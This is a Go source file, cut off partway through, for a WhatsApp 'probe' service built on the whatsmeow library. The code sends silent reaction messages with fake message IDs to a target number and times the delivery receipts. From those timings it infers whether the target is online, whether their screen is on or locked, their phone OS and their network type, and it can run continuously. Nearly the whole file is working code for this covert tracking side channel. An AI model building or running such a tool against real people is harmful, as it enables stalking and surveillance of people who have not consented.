package probe

import (
	"context"
	"crypto/rand"
	"database/sql"
	"encoding/hex"
	"fmt"
	"math"
	"sort"
	"strings"
	"sync"
	"time"

	"google.golang.org/protobuf/proto"

	"go.mau.fi/whatsmeow"
	"go.mau.fi/whatsmeow/store/sqlstore"
	"go.mau.fi/whatsmeow/types"
	"go.mau.fi/whatsmeow/types/events"
	waLog "go.mau.fi/whatsmeow/util/log"
	waProto "go.mau.fi/whatsmeow/binary/proto"

	_ "modernc.org/sqlite"
)

// Logger is a function that handles log strings
type Logger func(format string, v ...interface{})

// Config holds all configuration for a probe session
type Config struct {
	ClientDBPath string
	ProbeDBPath  string
	TargetJID    string
	RateMs       int
	Emoji        string
	SampleSize   int
	Analyze      bool
	BaseMsgID    string
	Silent       bool
	LoginOnly    bool
	CheckOS      bool
	MaxRuntime   time.Duration
	BurstMode    bool
	Calibrate    bool
	Continuous   bool   // Loop indefinitely?
	MessageBody  string // Custom text message content
}

// OSDetectionResult holds multi-signal OS detection results
type OSDetectionResult struct {
	OS              string   // "iOS", "Android", "Desktop/Web", "Unknown"
	Confidence      float64  // 0-100%
	Method          string   // Primary detection method used
	Signals         []string // All signals that contributed
	SessionLatency  float64  // Prekey fetch latency in ms
	DeviceID        uint16   // Device ID from JID
	MessageIDPrefix string   // First 4 chars of message ID pattern
}

// Service manages the probing session
type Service struct {
	config          Config
	log             Logger
	cancel          context.CancelFunc
	wg              sync.WaitGroup
	devices         []string
	networkBaseline float64           // Median RTT to self in ms (calibration)
	isCalibrated    bool
	osResult        *OSDetectionResult // Multi-signal OS detection result
}

// ProbeInfo holds info about a single reaction message we sent.
type ProbeInfo struct {
	ProbeID   int64
	Action    string    // "ADD" or "REMOVE"
	SendTime  time.Time // Monotonic clock - immune to NTP jumps
	MessageID string
}

// DBWriteRequest represents a database write operation
type DBWriteRequest struct {
	Query  string
	Args   []interface{}
	Done   chan error
}

// ProbeRecorder tracks sent probes and writes RTT samples into SQLite.
type ProbeRecorder struct {
	mu          sync.Mutex
	db          *sql.DB
	dbWriteChan chan DBWriteRequest  // Channel for serialized DB writes
	sent        map[string]ProbeInfo // key: reaction msg ID
	log         Logger
	stopChan    chan struct{}
	wg          sync.WaitGroup
}

// NewProbeRecorder creates a new recorder with a dedicated DB writer goroutine
func NewProbeRecorder(db *sql.DB, log Logger) *ProbeRecorder {
	pr := &ProbeRecorder{
		db:          db,
		dbWriteChan: make(chan DBWriteRequest, 100), // Buffered channel
		sent:        make(map[string]ProbeInfo),
		log:         log,
		stopChan:    make(chan struct{}),
	}
	pr.wg.Add(1)
	go pr.dbWriterLoop()
	return pr
}

// dbWriterLoop handles all DB writes in a single goroutine (no races)
func (pr *ProbeRecorder) dbWriterLoop() {
	defer pr.wg.Done()
	for {
		select {
		case req := <-pr.dbWriteChan:
			_, err := pr.db.Exec(req.Query, req.Args...)
			if req.Done != nil {
				req.Done <- err
			}
		case <-pr.stopChan:
			// Drain remaining writes
			for {
				select {
				case req := <-pr.dbWriteChan:
					_, err := pr.db.Exec(req.Query, req.Args...)
					if req.Done != nil {
						req.Done <- err
					}
				default:
					return
				}
			}
		}
	}
}

// Close stops the DB writer goroutine
func (pr *ProbeRecorder) Close() {
	close(pr.stopChan)
	pr.wg.Wait()
}

// WriteAsync sends a write request to the DB writer (fire and forget)
func (pr *ProbeRecorder) WriteAsync(query string, args ...interface{}) {
	select {
	case pr.dbWriteChan <- DBWriteRequest{Query: query, Args: args}:
	default:
		pr.log("Warning: DB write channel full, dropping write")
	}
}

// NewService creates a new Probe Service
func NewService(cfg Config, logger Logger) *Service {
	if logger == nil {
		logger = func(format string, v ...interface{}) { fmt.Printf(format+"\n", v...) }
	}
	return &Service{
		config: cfg,
		log:    logger,
	}
}

// Stop cancels the current probing session
func (s *Service) Stop() {
	if s.cancel != nil {
		s.log("Stopping probe service...")
		s.cancel()
	}
	s.wg.Wait()
}

// calibrate sends 10 silent pings to the attacker's own number to measure network baseline
func (s *Service) calibrate(ctx context.Context, client *whatsmeow.Client, selfJID types.JID) error {
	s.log("🔧 CALIBRATING: Measuring network baseline...")
	
	var rtts []float64
	fakeID := generateFakeMessageID()
	
	for i := 0; i < 10; i++ {
		start := time.Now()
		
		// Send silent ping to self
		emoji := "❤️"
		reaction := &waProto.ReactionMessage{
			Key: &waProto.MessageKey{
				RemoteJID: proto.String(selfJID.String()),
				FromMe:    proto.Bool(true),
				ID:        proto.String(fakeID),
			},
			Text:              proto.String(emoji),
			SenderTimestampMS: proto.Int64(time.Now().UnixMilli()),
		}
		
		_, err := client.SendMessage(ctx, selfJID, &waProto.Message{ReactionMessage: reaction})
		if err != nil {
			s.log("   Calibration ping %d failed: %v", i+1, err)
			continue
		}
		
		// Wait a bit for receipt (self-pings are fast)
		time.Sleep(100 * time.Millisecond)
		rtt := float64(time.Since(start).Milliseconds())
		rtts = append(rtts, rtt)
		s.log("   Calibration ping %d: %.0fms", i+1, rtt)
		
		time.Sleep(200 * time.Millisecond) // Avoid rate limiting
	}
	
	if len(rtts) < 5 {
		s.log("⚠️  Calibration incomplete (only %d samples)", len(rtts))
		return nil
	}
	
	s.networkBaseline = median(rtts)
	s.isCalibrated = true
	s.log("✅ Network Baseline: %.0fms (median of %d samples)", s.networkBaseline, len(rtts))
	
	return nil
}

// Run starts the probing session. This is blocking until finished or stopped.
func (s *Service) Run(ctx context.Context) error {
	// Create a cancellable context for this run
	ctx, s.cancel = context.WithCancel(ctx)
	defer s.cancel()

	s.wg.Add(1)
	defer s.wg.Done()

	cfg := s.config

	
	var toJID types.JID
	var err error
	if !cfg.LoginOnly {
		// Validate Target JID only if probing
		if !strings.Contains(cfg.TargetJID, "@") {
			cfg.TargetJID += "@s.whatsapp.net"
		}
		toJID, err = types.ParseJID(cfg.TargetJID)
		if err != nil {
			return fmt.Errorf("invalid JID %q: %v", cfg.TargetJID, err)
		}
	}

	// Database Setup
	s.log("Opening Whatsmeow store: %s", cfg.ClientDBPath)
	dbLogger := waLog.Stdout("whatsmeow", "INFO", true)
	
	dsn := fmt.Sprintf("file:%s?_pragma=foreign_keys(1)&_pragma=busy_timeout(30000)&_pragma=journal_mode(WAL)", cfg.ClientDBPath)
	db, err := sql.Open("sqlite", dsn)
	if err != nil {
		return fmt.Errorf("failed to open database: %v", err)
	}
	// CRITICAL: Close DB when Run() exits to release file lock for Logout
	defer db.Close()
	
	storeContainer := sqlstore.NewWithDB(db, "sqlite", dbLogger)
	if err := storeContainer.Upgrade(ctx); err != nil {
		return fmt.Errorf("failed to init/upgrade database: %v", err)
	}

	device, err := storeContainer.GetFirstDevice(ctx)
	if err != nil {
		return fmt.Errorf("failed to get device: %v", err)
	}

	client := whatsmeow.NewClient(device, dbLogger)
	defer client.Disconnect()

	// Handle Pairing if needed
	if client.Store.ID == nil {
		qrChan, _ := client.GetQRChannel(ctx)
		err = client.Connect()
		if err != nil {
			return fmt.Errorf("failed to connect: %v", err)
		}
		
		s.log("⚠️  Session not found. Please scan QR code to pair.")
		
		// If using Web UI, this special prefix will trigger QR display
		// We wait for the first "success" event to exit the styling loop
		// But in a real scenario, we might want to block until paired.
		
		// We need to consume the channel in a goroutine or block here? 
		// If we block here, we can't run the rest of the code. 
		// But we shouldn't run the rest until paired anyway.
		
		for evt := range qrChan {
			if evt.Event == "code" {
				s.log("QRCODE:" + evt.Code)
				s.log("   Scan this code on WhatsApp (Settings -> Linked Devices)")
			} else {
				s.log("Pairing event: %s", evt.Event)
			}
		}
		s.log("✅ Successfully paired!")
		s.log("QRCODE:HIDE") // Signal Web UI to hide QR
	} else {
		s.log("Connecting WhatsApp client...")
		if err := client.Connect(); err != nil {
			return fmt.Errorf("failed to connect: %v", err)
		}
		s.log("Connected.")
	}
	
	if cfg.LoginOnly {
		s.log("Login Only mode active. Keeping connection alive...")
		<-ctx.Done()
		return nil
	}

	// Always Check/Log Target Devices
	err = s.checkOS(ctx, client, toJID)
	if err != nil {
		s.log("Warning: Failed to fetch device list: %v", err)
	}
	
	if cfg.CheckOS {
		return nil // If only checking OS, return here
	}

	// Init Probe DB
	probeDB, err := initProbeDB(cfg.ProbeDBPath)
	if err != nil {
		return fmt.Errorf("failed to open probe DB: %v", err)
	}
	defer probeDB.Close()

	// Create recorder with channel-based DB writer
	recorder := NewProbeRecorder(probeDB, s.log)
	defer recorder.Close()
	
	client.AddEventHandler(func(evt interface{}) {
		if v, ok := evt.(*events.Receipt); ok {
			recorder.HandleReceipt(v)
		}
	})

	// Base Message Setup
	var baseMsgID string
	if !cfg.Silent && cfg.MessageBody != "" {
		s.log("Custom Message Mode: Sending base message '%s'...", cfg.MessageBody)
		msg := &waProto.Message{Conversation: proto.String(cfg.MessageBody)}
		resp, err := client.SendMessage(ctx, toJID, msg)
		if err != nil {
			return fmt.Errorf("failed to send base message: %v", err)
		}
		baseMsgID = resp.ID
		s.log("Base message sent (ID: %s). Starting reaction probes...", baseMsgID)
	} else if cfg.Silent {
		baseMsgID = generateFakeMessageID()
		s.log("SILENT MODE: Using generated fake message ID: %s", baseMsgID)
	} else {
		baseMsgID, err = s.ensureBaseMessageID(ctx, client, toJID, cfg.BaseMsgID)
		if err != nil {
			return fmt.Errorf("failed to obtain base message ID: %v", err)
		}
		s.log("Base message ID for reactions: %s", baseMsgID)
	}

	// Probe Loop
	interval := time.Duration(cfg.RateMs) * time.Millisecond
	s.log("Starting probe loop: interval=%v, emoji=%q", interval, cfg.Emoji)
	
	if cfg.Analyze {
		s.log("ANALYSIS MODE ENABLED: Collecting %d samples...", cfg.SampleSize)
	}


	probesSent := 0
	startProbeID := -1
	nextIsAdd := true

	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			if cfg.Analyze && probesSent > 0 {
				s.log("Probe stopped. Analyzing collected data (Wait 2s for receipts)...")
				time.Sleep(2 * time.Second)
				s.performAnalysis(probeDB, startProbeID, startProbeID+probesSent)
			}
			return nil
		case <-ticker.C:
			// Continuous mode ignored SampleSize for stopping, but we still count
			if !cfg.Continuous && probesSent >= cfg.SampleSize {
				if cfg.Analyze {
					s.log("Sent %d samples. Waiting 5 seconds for final receipts...", cfg.SampleSize)
					time.Sleep(5 * time.Second)
					
					// Perform Analysis
					s.performAnalysis(probeDB, startProbeID, startProbeID+probesSent)
				}
				return nil
			}

			// Capture probe ID - use synchronous write for INSERT RETURNING
			var currentProbeID int64
			initTS := time.Now().UnixNano()
			err := probeDB.QueryRow("INSERT INTO probes (probe_id, action, msg_id, send_ts_ns, receipt_ts_ns, receipt_type) VALUES (?, ?, ?, ?, 0, '') RETURNING id", probesSent+1, "PENDING", "", initTS).Scan(&currentProbeID)
			
			if err != nil {
				s.log("Error inserting probe: %v", err)
				continue
			}

			if startProbeID == -1 {
				startProbeID = int(currentProbeID)
			}

			var sentMsgID string
			var errSend error

			// Determine Probe Type
			// Determine Probe Type
			// Always send Reaction (Silent or Standard)
			targetMsgID := baseMsgID
			if cfg.Silent {
				// Regenerate fake ID for every silent ping to avoid caching
				targetMsgID = generateFakeMessageID()
			}
			
			emoji := cfg.Emoji
			if emoji == "" { emoji = "🙂" }
			
			// Toggle Add/Remove to ensure network traffic handling is similar
			// For now, we only use ADD for simplicity and consistency with previous logic
			sentMsgID, errSend = s.sendReaction(ctx, client, toJID, targetMsgID, emoji, true)

			if errSend != nil {
				s.log("Failed to send probe: %v", errSend)
			} else {
				// Record send (Async Update)
				dbID := int64(currentProbeID)
				
				sendTime := time.Now()
				recorder.RegisterSend(types.MessageID(sentMsgID), "ADD", sendTime, dbID)
				
				recorder.WriteAsync("UPDATE probes SET multidevice_ts=?, msg_id=?, send_ts_ns=? WHERE id=?", 
					0, sentMsgID, sendTime.UnixNano(), dbID) 

				// Incremental Analysis: Use sliding window size based on SampleSize setting
				if probesSent > 0 {
					windowSize := cfg.SampleSize
					if windowSize < 1 { windowSize = 1 } // Safety
					
					windowStart := startProbeID + probesSent - windowSize
					// Lag analysis by 1 sample to give time for receipt
					// Range: windowStart to (startProbeID + probesSent - 1)
					analyzeEnd := startProbeID + probesSent - 1
					if analyzeEnd >= windowStart {
						go s.performAnalysis(probeDB, windowStart, analyzeEnd)
					}
				}

				probesSent++
				nextIsAdd = !nextIsAdd
				
				s.log("Probe %d sent (ID: %s)", probesSent, sentMsgID)
			}
		}
	}
}



// Helper methods (checkOS, ensureBaseMessageID, sendReaction, performAnalysis) 
// adapted to use s.log and s.config...

func (s *Service) checkOS(ctx context.Context, client *whatsmeow.Client, toJID types.JID) error {
	s.log("Fetching devices for %s...", toJID)
	devices, err := client.GetUserDevices(ctx, []types.JID{toJID})
	if err != nil {
		return err
	}
	if len(devices) == 0 {
		s.log("No device list returned.")
		s.devices = []string{}
	} else {
		s.devices = make([]string, len(devices))
		s.log("Found %d device(s):", len(devices))
		for i, dev := range devices {
			s.devices[i] = dev.String()
			s.log("  [%d] %s", i+1, dev.String())
		}
		s.log("Found %d device(s)", len(devices)) // Explicit log for Web UI parser
	}
	
	// Run multi-signal OS detection
	result := s.detectOSMultiSignal(ctx, client, toJID, devices)
	s.osResult = result
	
	s.log("OS DETECTION: %s (%.0f%%)", result.OS, result.Confidence)

	return nil
}

// detectOSMultiSignal uses multiple signals to detect OS type
// Signal 1: Device ID pattern (0 = primary phone, higher = linked devices)
// Signal 2: Session establishment timing (prekey fetch latency)
// Signal 3: Message ID prefix pattern analysis
func (s *Service) detectOSMultiSignal(ctx context.Context, client *whatsmeow.Client, toJID types.JID, devices []types.JID) *OSDetectionResult {
	result := &OSDetectionResult{
		OS:         "Unknown",
		Confidence: 0,
		Signals:    []string{},
	}
	
	iosScore := 0
	androidScore := 0
	desktopScore := 0
	
	// Signal 1: Device ID Analysis
	// Device 0 = primary phone, 1+ = linked devices (Web/Desktop)
	primaryDeviceFound := false
	linkedDeviceCount := 0
	
	for _, dev := range devices {
		result.DeviceID = dev.Device
		if dev.Device == 0 {
			primaryDeviceFound = true
			result.Signals = append(result.Signals, "Primary device (Device ID 0)")
		} else {
			linkedDeviceCount++
		}
	}
	
	// Linked devices only = likely Desktop/Web user primarily
	if !primaryDeviceFound && linkedDeviceCount > 0 {
		desktopScore += 5
		result.Signals = append(result.Signals, fmt.Sprintf("%d linked device(s), no primary", linkedDeviceCount))
	}
	
	// Signal 2: Session establishment timing
	// Fetch prekey and measure latency - iOS APNS has different timing characteristics
	if len(devices) > 0 {
		sessionLatency := s.measureSessionTiming(ctx, client, devices[0])
		result.SessionLatency = sessionLatency
		
		if sessionLatency > 0 {
			// Session timing is primarily network + server latency
			// We CANNOT reliably detect OS from this - it varies too much
			// This is kept as a WEAK signal only
			//
			// Very rough heuristics (low confidence):
			// - Desktop/Web users tend to have faster responses (always online)
			// - The rest is mostly network dependent, not OS dependent
			if sessionLatency < 100.0 {
				desktopScore += 2
				result.Signals = append(result.Signals, fmt.Sprintf("Fast session %.0fms (possibly Desktop)", sessionLatency))
			}
			// Don't try to distinguish iOS from Android by timing - it's unreliable
		}
	}
	
	// NOTE: Message ID analysis REMOVED - we were detecting OUR client's ID format,
	// not the target's. whatsmeow uses 3EB0 prefix which is same as iOS/Web.
	// To detect target's OS by message ID, we'd need to receive a message FROM them.
	
	// Signal 3: Try to get message IDs from client's message_secrets table
	// This contains message IDs from messages the target has sent us
	targetMsgID := s.getTargetMessageIDFromDB(toJID)
	if targetMsgID != "" {
		result.MessageIDPrefix = targetMsgID
		os, conf := s.analyzeMessageIDForOS(targetMsgID)
		if os != "Unknown" {
			switch os {
			case "Android":
				androidScore += 5
			case "iOS/Web":
				iosScore += 3
				desktopScore += 2
			case "iOS":
				iosScore += 5
			}
			result.Signals = append(result.Signals, fmt.Sprintf("Message ID '%s' → %s (%.0f%%)", targetMsgID[:min(8, len(targetMsgID))], os, conf))
		}
	}
	
	// Add a signal based on device count and type
	// Multiple devices often indicates iPhone (iCloud sync) or power user
	if len(devices) > 1 {
		// Having linked devices doesn't strongly indicate OS
		result.Signals = append(result.Signals, fmt.Sprintf("%d devices detected", len(devices)))
	}
	
	// Since we have very limited reliable signals, be honest about it
	totalScore := iosScore + androidScore + desktopScore
	if totalScore == 0 {
		result.OS = "Unknown"
		result.Confidence = 0
		result.Method = "No reliable signals available"
		result.Signals = append(result.Signals, "⚠️ Cannot detect target OS without receiving message from them")
		return result
	}
	
	// Determine winner
	if iosScore > androidScore && iosScore > desktopScore {
		result.OS = "iOS"
		result.Confidence = float64(iosScore) / float64(totalScore) * 100.0
		result.Method = "Multi-signal (iOS dominant)"
	} else if androidScore > iosScore && androidScore > desktopScore {
		result.OS = "Android"
		result.Confidence = float64(androidScore) / float64(totalScore) * 100.0
		result.Method = "Multi-signal (Android dominant)"
	} else if desktopScore > iosScore && desktopScore > androidScore {
		result.OS = "Desktop/Web"
		result.Confidence = float64(desktopScore) / float64(totalScore) * 100.0
		result.Method = "Multi-signal (Desktop dominant)"
	} else {
		// Tie or unclear - be honest
		result.OS = "Unknown"
		result.Confidence = 30.0
		result.Method = "Cannot determine OS reliably"
		result.Signals = append(result.Signals, "⚠️ Insufficient signals for OS detection")
	}
	
	// Reduce confidence since our signals are weak
	if result.OS != "Unknown" && result.OS != "Desktop/Web" {
		result.Confidence = math.Min(result.Confidence, 50.0) // Cap at 50% for iOS/Android
		result.Signals = append(result.Signals, "⚠️ Low confidence - need target message for accurate detection")
	}
	
	return result
}

// measureSessionTiming measures prekey fetch latency using DangerousInternals
func (s *Service) measureSessionTiming(ctx context.Context, client *whatsmeow.Client, deviceJID types.JID) float64 {
	start := time.Now()
	
	// Use DangerousInternals to fetch prekey bundle and measure timing
	internals := client.DangerousInternals()
	bundles := internals.FetchPreKeysNoError(ctx, []types.JID{deviceJID})
	
	latency := float64(time.Since(start).Milliseconds())
	
	if len(bundles) == 0 {
		s.log("   ⚠️  No prekey bundle returned (device may be offline)")
		return 0
	}
	
	return latency
}

// analyzeMessageIDPattern sends a minimal probe and returns the message ID for analysis
func (s *Service) analyzeMessageIDPattern(ctx context.Context, client *whatsmeow.Client, toJID types.JID) string {
	// Send a reaction to a fake message ID - this is silent and generates a response ID
	fakeTargetID := generateFakeMessageID()
	
	reaction := &waProto.ReactionMessage{
		Key: &waProto.MessageKey{
			RemoteJID: proto.String(toJID.String()),
			FromMe:    proto.Bool(true),
			ID:        proto.String(fakeTargetID),
		},
		Text:              proto.String("❤️"),
		SenderTimestampMS: proto.Int64(time.Now().UnixMilli()),
	}
	
	resp, err := client.SendMessage(ctx, toJID, &waProto.Message{ReactionMessage: reaction})
	if err != nil {
		s.log("   ⚠️  Could not send test message for ID analysis: %v", err)
		return ""
	}
	
	return resp.ID
}

// getTargetMessageIDFromDB queries the whatsmeow message_secrets table for message IDs from the target
// Message IDs are stored when we receive messages from a contact
// getTargetMessageIDFromDB queries the whatsmeow message_secrets table for message IDs from the target
// Message IDs are stored when we receive messages from a contact
func (s *Service) getTargetMessageIDFromDB(targetJID types.JID) string {
	// Open the client database
	db, err := sql.Open("sqlite", s.config.ClientDBPath+"?_foreign_keys=on")
	if err != nil {
		s.log("   ⚠️  Could not open client DB: %v", err)
		return ""
	}
	defer db.Close()
	
	targetStr := targetJID.ToNonAD().String()
	
	var messageID string
	err = db.QueryRow(`
		SELECT message_id FROM whatsmeow_message_secrets 
		WHERE chat_jid LIKE ? OR sender_jid LIKE ?
		ORDER BY rowid DESC LIMIT 1
	`, targetStr+"%", targetStr+"%").Scan(&messageID)
	
	if err != nil {
		// Silent failure is expected if no messages exist
		return ""
	}
	
	return messageID
}

// analyzeMessageIDForOS detects OS from message ID prefix patterns
// Based on research: Android uses 32-byte hex IDs (often BAE5/3A but can be random)
// iOS/Web use 3EB0 prefix
func (s *Service) analyzeMessageIDForOS(messageID string) (os string, confidence float64) {
	if len(messageID) < 4 {
		return "Unknown", 0
	}
	
	// iOS/Web/Desktop ALWAYS start with 3EB0
	if strings.HasPrefix(messageID, "3EB0") {
		// Ambiguous: could be iOS or Web/Desktop
		// Shorter IDs (<=20 chars) are often Web/Desktop, but not always
		if len(messageID) <= 20 {
			return "iOS/Web", 65.0
		}
		return "iOS/Web", 60.0
	}
	
	// Android IDs are typically 32-character hex strings
	// They don't have a fixed prefix (BAE5 and 3A are common but not exclusive)
	// If it's a long hex string (>=20 chars) and NOT 3EB0, it's almost certainly Android
	if len(messageID) >= 20 {
		return "Android", 90.0
	}
	
	// Fallbacks for known Android prefixes just in case logic changes
	if strings.HasPrefix(messageID, "BAE") || strings.HasPrefix(messageID, "3A") {
		return "Android", 90.0
	}
	
	if messageID[0] >= '0' && messageID[0] <= '9' {
		return "Android", 50.0
	}
	
	return "Unknown", 20.0
}



func (s *Service) ensureBaseMessageID(ctx context.Context, client *whatsmeow.Client, toJID types.JID, provided string) (string, error) {
	if provided != "" {
		return provided, nil
	}
	s.log("No -base-msg-id provided, sending 'Hello World'...")
	msg := &waProto.Message{Conversation: proto.String("Hello World!")}
	resp, err := client.SendMessage(ctx, toJID, msg)
	if err != nil {
		return "", err
	}
	return resp.ID, nil
}

func (s *Service) sendReaction(ctx context.Context, client *whatsmeow.Client, toJID types.JID, msgID, emoji string, add bool) (string, error) {
	var reaction *waProto.ReactionMessage
	if add {
		reaction = &waProto.ReactionMessage{
			Key: &waProto.MessageKey{
				RemoteJID: proto.String(toJID.String()),
				FromMe:    proto.Bool(true),
				ID:        proto.String(msgID),
			},
			Text:              proto.String(emoji),
			SenderTimestampMS: proto.Int64(time.Now().UnixMilli()),
		}
	} else {
		reaction = &waProto.ReactionMessage{
			Key: &waProto.MessageKey{
				RemoteJID: proto.String(toJID.String()),
				FromMe:    proto.Bool(true),
				ID:        proto.String(msgID),
			},
			Text:              proto.String(""), // Empty string removes reaction
			SenderTimestampMS: proto.Int64(time.Now().UnixMilli()),
		}
	}
	resp, err := client.SendMessage(ctx, toJID, &waProto.Message{ReactionMessage: reaction})
	if err == nil {
		return resp.ID, nil
	}
	return "", err
}

// Robust Statistics Helpers

// median calculates the median of a sorted slice
func median(data []float64) float64 {
	if len(data) == 0 {
		return 0
	}
	sorted := make([]float64, len(data))
	copy(sorted, data)
	sort.Float64s(sorted)
	
	n := len(sorted)
	if n%2 == 0 {
		return (sorted[n/2-1] + sorted[n/2]) / 2
	}
	return sorted[n/2]
}

// mad calculates Median Absolute Deviation - robust alternative to StdDev
func mad(data []float64, med float64) float64 {
	if len(data) == 0 {
		return 0
	}
	deviations := make([]float64, len(data))
	for i, v := range data {
		deviations[i] = math.Abs(v - med)
	}
	return median(deviations)
}

// percentile calculates the p-th percentile (0-100) of data
func percentile(data []float64, p float64) float64 {
	if len(data) == 0 {
		return 0
	}
	sorted := make([]float64, len(data))
	copy(sorted, data)
	sort.Float64s(sorted)
	
	idx := p / 100.0 * float64(len(sorted)-1)
	lower := int(idx)
	upper := lower + 1
	if upper >= len(sorted) {
		return sorted[len(sorted)-1]
	}
	frac := idx - float64(lower)
	return sorted[lower]*(1-frac) + sorted[upper]*frac
}

func (s *Service) performAnalysis(db *sql.DB, startID, endID int) {
	s.log("========== STATISTICAL ANALYSIS REPORT ==========")
	s.log("Target Devices List:")
	if len(s.devices) == 0 {
		s.log("  (None found)")
	}
	for i, d := range s.devices {
		s.log("  [%d] %s", i+1, d)
	}
	s.log("Analyzing Probe Range: %d to %d", startID, endID)

	rows, err := db.Query(`
		SELECT send_ts_ns, receipt_ts_ns
		FROM probes
		WHERE id BETWEEN ? AND ? AND send_ts_ns > 0
		ORDER BY id ASC
	`, startID, endID)
	if err != nil {
		s.log("Analysis DB error: %v", err)
		return
	}
	defer rows.Close()

	var rtts []float64
	var total, lost int

	for rows.Next() {
		var send, receipt int64
		if err := rows.Scan(&send, &receipt); err == nil {
			total++
			if receipt > 0 {
				rtt := float64(receipt - send) / 1000000.0
				rtts = append(rtts, rtt)
			} else {
				lost++
			}
		}
	}
	
	if total == 0 {
		s.log("No probes found in range.")
		return
	}

	lossPct := float64(lost) / float64(total) * 100
	s.log("Packet Loss: %.1f%% (%d/%d)", lossPct, lost, total)

	if len(rtts) == 0 {
		s.log("Samples Collected: 0 (100%% Loss)")
		s.log("--- STATUS ---")
		s.log(">> Device Status: OFFLINE (No Receipts)")
		s.log("Result: OFFLINE")
		return
	}

	// Force OFFLINE if packet loss is high
	if lossPct > 40.0 {
		s.log("--- STATUS ---")
		s.log(">> Device Status: OFFLINE (High Loss %.0f%%)", lossPct)
		s.log("Result: OFFLINE")
		s.log("Reason: Packet loss > 40%%")
		return
	}

	s.log("--- STATUS ---")
	s.log(">> Device Status: ONLINE")

	if len(rtts) < 5 {
		s.log("⚠️  Samples Collected: %d. Low sample size for reliable detection.", len(rtts))
	}

	// Calculate core statistics
	var sum, minVal, maxVal float64
	minVal = rtts[0]
	maxVal = rtts[0]
	for _, v := range rtts {
		sum += v
		if v < minVal { minVal = v }
		if v > maxVal { maxVal = v }
	}
	mean := sum / float64(len(rtts))
	
	var varianceSum float64
	for _, v := range rtts {
		varianceSum += math.Pow(v-mean, 2)
	}
	stdDev := math.Sqrt(varianceSum / float64(len(rtts)))
	cv := (stdDev / mean) * 100.0

	// ROBUST STATISTICS (outlier-resistant)
	med := median(rtts)
	madVal := mad(rtts, med)
	
	// STEP 1: OS DETECTION - Use Multi-Signal result from checkOS
	detectedOS := "UNKNOWN"
	osReason := ""
	osConfidence := 0.0
	
	// Use pre-computed multi-signal detection if available
	if s.osResult != nil && s.osResult.OS != "Unknown" {
		detectedOS = s.osResult.OS
		osReason = s.osResult.Method
		osConfidence = s.osResult.Confidence
	} else {
		detectedOS = "Unknown"
		osReason = "Need message from target to detect OS"
	}
	
	s.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
	s.log("📊 PROBE ANALYSIS REPORT")
	s.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
	s.log("LATENCY: Mean=%.0fms | Median=%.0fms | Min=%.0fms | Max=%.0fms", mean, med, minVal, maxVal)
	s.log("JITTER : MAD=%.0fms | CV=%.1f%%", madVal, cv)
	s.log("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
	
	s.log("📱 OS DETECTION: %s (%.0f%%)", detectedOS, osConfidence)
	if detectedOS == "Unknown" {
		s.log("   ⚠️  %s", osReason)
	} else {
		s.log("   Method: %s", osReason)
		if s.osResult != nil && s.osResult.MessageIDPrefix != "" {
			s.log("   Proof:  Message ID %s... -> %s", s.osResult.MessageIDPrefix[:min(8,len(s.osResult.MessageIDPrefix))], detectedOS)
		}
	}
	
	// STEP 2: OS-SPECIFIC SCREEN STATE DETECTION
	deviceState := "UNKNOWN"
	stateReason := ""
	
	// Check for iOS (includes "Possibly iOS")
	if strings.Contains(detectedOS, "iOS") {
		if mean < 1000.0 && minVal < 900.0 {
			deviceState = "📱 Active / Screen ON"
			stateReason = fmt.Sprintf("Mean %.0fms < 1000ms (iOS active)", mean)
		} else if mean > 1500.0 {
			deviceState = "🔒 Screen OFF / Locked"
			stateReason = fmt.Sprintf("Mean %.0fms > 1500ms (iOS locked)", mean)
		} else {
			deviceState = "📱 Background / Idle"
			stateReason = fmt.Sprintf("Mean %.0fms between thresholds", mean)
		}
	} else if strings.Contains(detectedOS, "Android") {
		if mean < 500.0 && minVal < 400.0 {
			deviceState = "📱 App in FOREGROUND"
			stateReason = fmt.Sprintf("Mean %.0fms < 500ms (Android foreground)", mean)
		} else if mean < 1000.0 {
			deviceState = "📱 Screen ON / Background"
			stateReason = fmt.Sprintf("Mean %.0fms < 1000ms (Android active)", mean)
		} else if mean > 1200.0 {
			if cv > 50.0 {
				deviceState = "🔒 Screen OFF / Doze Mode"
				stateReason = fmt.Sprintf("Mean %.0fms + High CV (Doze)", mean)
			} else {
				deviceState = "🔒 Screen OFF / Deep Sleep"
				stateReason = fmt.Sprintf("Mean %.0fms (deep sleep)", mean)
			}
		} else {
			deviceState = "📱 Device IDLE"
			stateReason = fmt.Sprintf("Mean %.0fms in idle range", mean)
		}
	} else if strings.Contains(detectedOS, "Desktop") || strings.Contains(detectedOS, "Web") {
		// Desktop/Web is always online
		deviceState = "💻 Desktop/Web Active"
		stateReason = fmt.Sprintf("Mean %.0fms (desktop always online)", mean)
	} else {
		if mean < 600.0 {
			deviceState = "📱 Active"
			stateReason = fmt.Sprintf("Mean %.0fms < 600ms", mean)
		} else if mean < 1500.0 {
			deviceState = "📱 Background"
			stateReason = fmt.Sprintf("Mean %.0fms between 600-1500ms", mean)
		} else {
			deviceState = "🔒 Likely Locked"
			stateReason = fmt.Sprintf("Mean %.0fms > 1500ms", mean)
		}
	}
	
	s.log("📊 DEVICE STATE")
	s.log("   Result: %s", deviceState)
	s.log("   Reason: %s", stateReason)
	
	// NETWORK DETECTION - Enhanced Multi-Signal
	networkType := "UNKNOWN"
	networkReason := ""
	
	// Calculate additional metrics for better detection
	p5 := percentile(rtts, 5)
	p95 := percentile(rtts, 95)
	spread := p95 - p5 // Interquartile-like spread
	jitterRatio := madVal / med // Normalized jitter
	
	// WiFi signature: Low jitter, consistent timing, fast min
	// Cellular signature: High jitter, wide spread, variable timing
	
	wifiScore := 0
	cellScore := 0
	
	// Signal 1: Jitter ratio (MAD/Median)
	if jitterRatio < 0.1 {
		wifiScore += 3
		networkReason += "Very low jitter; "
	} else if jitterRatio < 0.25 {
		wifiScore += 2
		networkReason += "Low jitter; "
	} else if jitterRatio > 0.5 {
		cellScore += 3
		networkReason += "High jitter; "
	} else if jitterRatio > 0.3 {
		cellScore += 2
		networkReason += "Moderate jitter; "
	}
	
	// Signal 2: P95-P5 spread
	if spread < 200.0 {
		wifiScore += 2
		networkReason += "Tight spread; "
	} else if spread > 1000.0 {
